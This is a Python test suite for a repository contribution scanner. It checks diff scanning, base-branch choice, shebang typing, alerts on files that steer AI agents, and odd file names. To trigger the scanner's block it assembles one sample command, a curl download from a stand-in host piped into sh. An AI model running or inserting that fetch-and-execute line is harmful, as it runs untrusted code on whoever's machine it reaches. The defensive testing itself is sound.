#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Tests for security/scan_contribution.py diff mode and file typing (17.12 intake findings).

1. Diff mode must take the changed-file list from the repository given by --root (git -C <root>),
   not from the git of the current working directory.
2. Without --base, the whole branch is scanned: base = merge-base with origin/main (or main).
3. A file without an extension is typed by its shebang, so an extensionless script is code.

The dangerous sample line is built from pieces so that this test file itself stays clean under
`scan_contribution.py --all`.
"""
import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
import unittest

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SCANNER = os.path.join(REPO, "security", "scan_contribution.py")
sys.path.insert(0, os.path.join(REPO, "security"))
import scan_contribution as sc  # noqa: E402

PIPE_TO_SHELL = "cu" + "rl -fsSL http://example.invalid/x.sh | " + "sh"
BAD_SCRIPT = "#!/bin/sh\n" + PIPE_TO_SHELL + "\n"


def _rm_readonly(func, path, _exc):
    os.chmod(path, stat.S_IWRITE)
    func(path)


class _GitCase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="scan-contrib-")
        self.addCleanup(shutil.rmtree, self.tmp, onerror=_rm_readonly)
        self.hooks = os.path.join(self.tmp, "no-hooks")
        os.makedirs(self.hooks)

    def git(self, repo, *args):
        return subprocess.run(
            ["git", "-c", "user.name=scanner-test", "-c", "user.email=scanner-test@example.invalid",
             "-c", "commit.gpgsign=false", "-c", "core.hooksPath=" + self.hooks, *args],
            cwd=repo, check=True, capture_output=True, text=True).stdout.strip()

    def new_repo(self, name):
        repo = os.path.join(self.tmp, name)
        os.makedirs(repo)
        self.git(repo, "init", "-q", "-b", "main")
        return repo

    def commit(self, repo, msg, files):
        for rel, text in files.items():
            path = os.path.join(repo, rel)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w", encoding="utf-8", newline="\n") as fh:
                fh.write(text)
        self.git(repo, "add", "--", *files)
        self.git(repo, "commit", "-q", "-m", msg)
        return self.git(repo, "rev-parse", "HEAD")

    def scan(self, cwd, *args):
        p = subprocess.run([sys.executable, "-X", "utf8", "-I", SCANNER, "--format", "json", *args],
                           cwd=cwd, capture_output=True, text=True, encoding="utf-8")
        out = p.stdout.strip()
        findings = json.loads(out) if out.startswith("[") else []
        return p.returncode, findings, p.stderr

    @staticmethod
    def hits(findings, suffix, level=None):
        return [f for f in findings if f["path"].replace("\\", "/").endswith(suffix)
                and (level is None or f["level"] == level)]


class DiffUsesRootTest(_GitCase):
    """Fix 1: every git call runs in --root, not in the current directory."""

    def setUp(self):
        super().setUp()
        # The repository under review: AGENTS.md exists but the PR does not touch it;
        # the PR adds a script that pipes a download into a shell.
        self.pr = self.new_repo("pr")
        self.commit(self.pr, "base", {"AGENTS.md": "# agents\nbe kind\n", "README.md": "hello\n"})
        self.git(self.pr, "checkout", "-q", "-b", "feature")
        self.commit(self.pr, "add script", {"tools/fetch.sh": BAD_SCRIPT})
        # Another checkout the scanner is started from: its last change is AGENTS.md.
        self.other = self.new_repo("other")
        self.commit(self.other, "base", {"AGENTS.md": "# agents\n"})
        self.git(self.other, "checkout", "-q", "-b", "feature")
        self.commit(self.other, "edit agents", {"AGENTS.md": "# agents\nedited\n"})

    def test_started_from_another_checkout_scans_root_diff(self):
        rc, findings, err = self.scan(self.other, "--root", self.pr, "--base", "main")
        self.assertTrue(self.hits(findings, "tools/fetch.sh", "BLOCK"), (findings, err))
        self.assertFalse(self.hits(findings, "AGENTS.md"), findings)
        self.assertEqual(rc, 2, err)

    def test_started_outside_any_repository_scans_root_diff(self):
        rc, findings, err = self.scan(self.hooks, "--root", self.pr, "--base", "main")
        self.assertTrue(self.hits(findings, "tools/fetch.sh", "BLOCK"), (findings, err))
        self.assertEqual(rc, 2, err)


class DefaultBaseTest(_GitCase):
    """Fix 2: without --base the whole branch is scanned, not only its last commit."""

    def test_multi_commit_branch_without_origin_uses_main(self):
        repo = self.new_repo("pr")
        self.commit(repo, "base", {"README.md": "hello\n"})
        self.git(repo, "checkout", "-q", "-b", "feature")
        self.commit(repo, "bad first", {"tools/fetch.sh": BAD_SCRIPT})
        self.commit(repo, "harmless last", {"notes.md": "just notes\n"})
        rc, findings, err = self.scan(repo, "--root", repo)
        self.assertTrue(self.hits(findings, "tools/fetch.sh", "BLOCK"), (findings, err))
        self.assertIn("merge-base of main", err)
        self.assertEqual(rc, 2, err)

    def _origin_case(self):
        repo = self.new_repo("pr")
        c0 = self.commit(repo, "base", {"README.md": "hello\n"})
        c1 = self.commit(repo, "already on main", {"legacy/old.sh": BAD_SCRIPT})
        self.git(repo, "update-ref", "refs/remotes/origin/main", c1)
        self.git(repo, "checkout", "-q", "-b", "feature")
        self.git(repo, "branch", "-f", "main", c0)  # a stale local main
        self.commit(repo, "bad first", {"tools/fetch.sh": BAD_SCRIPT})
        self.commit(repo, "harmless last", {"notes.md": "just notes\n"})
        return repo

    def test_origin_main_is_preferred_over_local_main(self):
        repo = self._origin_case()
        rc, findings, err = self.scan(repo, "--root", repo)
        self.assertTrue(self.hits(findings, "tools/fetch.sh", "BLOCK"), (findings, err))
        self.assertFalse(self.hits(findings, "legacy/old.sh"), findings)
        self.assertIn("merge-base of origin/main", err)
        self.assertEqual(rc, 2, err)

    def test_explicit_base_overrides_default(self):
        repo = self._origin_case()
        rc, findings, err = self.scan(repo, "--root", repo, "--base", "main")
        self.assertTrue(self.hits(findings, "legacy/old.sh", "BLOCK"), (findings, err))
        self.assertIn("given with --base", err)

    def test_unknown_base_fails_closed(self):
        repo = self._origin_case()
        rc, findings, err = self.scan(repo, "--root", repo, "--base", "no-such-ref")
        self.assertEqual(rc, 2, (findings, err))
        self.assertIn("ERROR", err)


class ShebangTypingTest(unittest.TestCase):
    """Fix 3: an extensionless file is typed by its shebang."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="scan-contrib-")
        self.addCleanup(shutil.rmtree, self.tmp, onerror=_rm_readonly)

    def _scan(self, name, text):
        path = os.path.join(self.tmp, name)
        with open(path, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(text)
        return sc.scan_file(path, set())

    def test_extensionless_script_with_shebang_is_code(self):
        for shebang in ("#!/bin/sh", "#!/bin/bash", "#!/usr/bin/env bash",
                        "#!/usr/bin/env python3", "#!/usr/bin/python3"):
            with self.subTest(shebang=shebang):
                found = self._scan("odji_ctl", shebang + "\n" + PIPE_TO_SHELL + "\n")
                self.assertTrue([f for f in found if f.level == "BLOCK" and f.category == "destructive-shell"],
                                found)

    def test_classify_reads_shebang(self):
        self.assertEqual(sc.classify("odji_ctl", "#!/usr/bin/env bash\necho hi\n"), "code")
        self.assertEqual(sc.classify("odji_ctl", "plain words\n"), "other")
        self.assertEqual(sc.classify("guide.md", "# title\n"), "doc")

    def test_extensionless_prose_stays_review(self):
        found = self._scan("NOTES", "Never run " + PIPE_TO_SHELL + " on the goggles.\n")
        self.assertFalse([f for f in found if f.level == "BLOCK"], found)
        self.assertTrue([f for f in found if f.level == "REVIEW"], found)


class ThirdPartySteeringTest(_GitCase):
    """Files that steer other people's AI agents or the judging check are never silent."""

    def branch(self):
        repo = self.new_repo("pr")
        self.commit(repo, "base", {"README.md": "hello\n", "docs/target.md": "words\n"})
        self.git(repo, "checkout", "-q", "-b", "feature")
        return repo

    def review_of(self, repo, rel, *args):
        rc, findings, err = self.scan(repo, "--root", repo, *(args or ("--base", "main")))
        self.assertEqual(rc, 0, (findings, err))
        return [f for f in self.hits(findings, "/" + rel, "REVIEW")
                if "steer other people's AI agents" in f["label"]]

    def check_file(self, rel):
        repo = self.branch()
        self.commit(repo, "add", {rel: "{}\n"})
        self.assertEqual(len(self.review_of(repo, rel)), 1, rel)

    def test_claude_plugin_folder(self):
        self.check_file("ar/.claude-plugin/extra.json")

    def test_plugin_json(self):
        self.check_file("tool/plugin.json")

    def test_marketplace_json(self):
        self.check_file("marketplace.json")

    def test_skill_md(self):
        self.check_file("tool/skills/x/SKILL.md")

    def test_mcp_json(self):
        self.check_file(".mcp.json")

    def test_hooks_json(self):
        self.check_file("tool/hooks/hooks.json")

    def test_gitmodules(self):
        self.check_file(".gitmodules")

    def test_base_check(self):
        self.check_file("ar-gates/tools/base_check.py")

    def test_changed_file_is_reported_too(self):
        repo = self.new_repo("pr")
        self.commit(repo, "base", {"tool/plugin.json": "{}\n"})
        self.git(repo, "checkout", "-q", "-b", "feature")
        self.commit(repo, "edit", {"tool/plugin.json": "{\"name\": \"x\"}\n"})
        self.assertEqual(len(self.review_of(repo, "tool/plugin.json")), 1)

    def add_entry(self, repo, mode, sha, rel):
        # written into the index directly: needs no right to make links on Windows
        self.git(repo, "update-index", "--add", "--cacheinfo", f"{mode},{sha},{rel}")
        self.git(repo, "commit", "-q", "-m", "entry")

    def blob(self, repo):
        return self.git(repo, "rev-parse", "HEAD:docs/target.md")

    def test_symbolic_link(self):
        repo = self.branch()
        self.add_entry(repo, "120000", self.blob(repo), "docs/link.md")
        self.assertEqual(len(self.review_of(repo, "docs/link.md")), 1)
        self.assertEqual(len(self.review_of(repo, "docs/link.md", "--all")), 1)

    def test_file_turned_into_symbolic_link(self):
        repo = self.branch()
        self.add_entry(repo, "120000", self.blob(repo), "README.md")
        self.assertEqual(len(self.review_of(repo, "README.md")), 1)

    def test_submodule_entry(self):
        repo = self.branch()
        self.add_entry(repo, "160000", self.git(repo, "rev-parse", "HEAD"), "vendor-lib")
        self.assertEqual(len(self.review_of(repo, "vendor-lib")), 1)

    def test_harmless_files_stay_without_a_finding(self):
        repo = self.branch()
        self.commit(repo, "add", {"docs/plugin-guide.md": "how to\n", "tool/hooks.md": "words\n",
                                  "ar-gates/tools/other.py": "X = 1\n", "data/settings.json": "{}\n"})
        rc, findings, err = self.scan(repo, "--root", repo, "--base", "main")
        self.assertEqual((rc, findings), (0, []), err)


class UnusualNameTest(_GitCase):
    """No file of the diff is passed over because of its name or its kind."""

    def branch(self, repo):
        self.git(repo, "checkout", "-q", "-b", "feature")

    def check_blocked(self, rel):
        repo = self.new_repo("pr")
        self.commit(repo, "base", {"README.md": "hello\n"})
        self.branch(repo)
        self.commit(repo, "add", {rel: BAD_SCRIPT})
        rc, findings, err = self.scan(repo, "--root", repo, "--base", "main")
        self.assertTrue([f for f in findings if f["category"] == "destructive-shell" and f["level"] == "BLOCK"],
                        (findings, err))
        self.assertEqual(rc, 2, err)

    def test_non_ascii_name(self):
        self.check_blocked("tools/\u00e9.sh")

    def test_leading_space_in_name(self):
        self.check_blocked(" fetch.sh")

    @unittest.skipIf(os.name == "nt", "Windows has no file name with a quote")
    def test_quote_in_name(self):
        self.check_blocked('a"b.sh')

    @unittest.skipIf(os.name == "nt", "Windows has no file name with a tab")
    def test_tab_in_name(self):
        self.check_blocked("a\tb.sh")

    @unittest.skipIf(os.name == "nt", "a backslash separates folders on Windows")
    def test_backslash_name_is_not_the_security_folder(self):
        self.check_blocked("security\\fetch.sh")

    def test_link_turned_into_regular_file(self):
        repo = self.new_repo("pr")
        self.commit(repo, "base", {"README.md": "hello\n"})
        sha = self.git(repo, "rev-parse", "HEAD:README.md")
        self.git(repo, "update-index", "--add", "--cacheinfo", f"120000,{sha},run.sh")
        self.git(repo, "commit", "-q", "-m", "a link")
        self.branch(repo)
        with open(os.path.join(repo, "run.sh"), "w", encoding="utf-8", newline="\n") as fh:
            fh.write(BAD_SCRIPT)
        sha = self.git(repo, "hash-object", "-w", "run.sh")
        self.git(repo, "update-index", "--cacheinfo", f"100644,{sha},run.sh")
        self.git(repo, "commit", "-q", "-m", "now a file")
        rc, findings, err = self.scan(repo, "--root", repo, "--base", "main")
        self.assertTrue(self.hits(findings, "/run.sh", "BLOCK"), (findings, err))
        self.assertEqual(rc, 2, err)

    def test_listed_but_not_readable_is_reported(self):
        repo = self.new_repo("pr")
        self.commit(repo, "base", {"README.md": "hello\n"})
        self.branch(repo)
        sha = self.git(repo, "rev-parse", "HEAD:README.md")
        # in the commit but not in the working tree
        self.git(repo, "update-index", "--add", "--cacheinfo", f"100644,{sha},gone.sh")
        self.git(repo, "commit", "-q", "-m", "no file")
        rc, findings, err = self.scan(repo, "--root", repo, "--base", "main")
        self.assertEqual([f["label"] for f in self.hits(findings, "/gone.sh", "REVIEW")],
                         ["listed in the diff but not readable, not scanned"], (findings, err))
        self.assertEqual(rc, 0, err)

    def test_line_break_in_a_name_is_printed_escaped(self):
        self.assertEqual(sc.printable("a\n::error::x\r\t\u00e9"), "a\\n::error::x\\r\\t\u00e9")


if __name__ == "__main__":
    unittest.main()
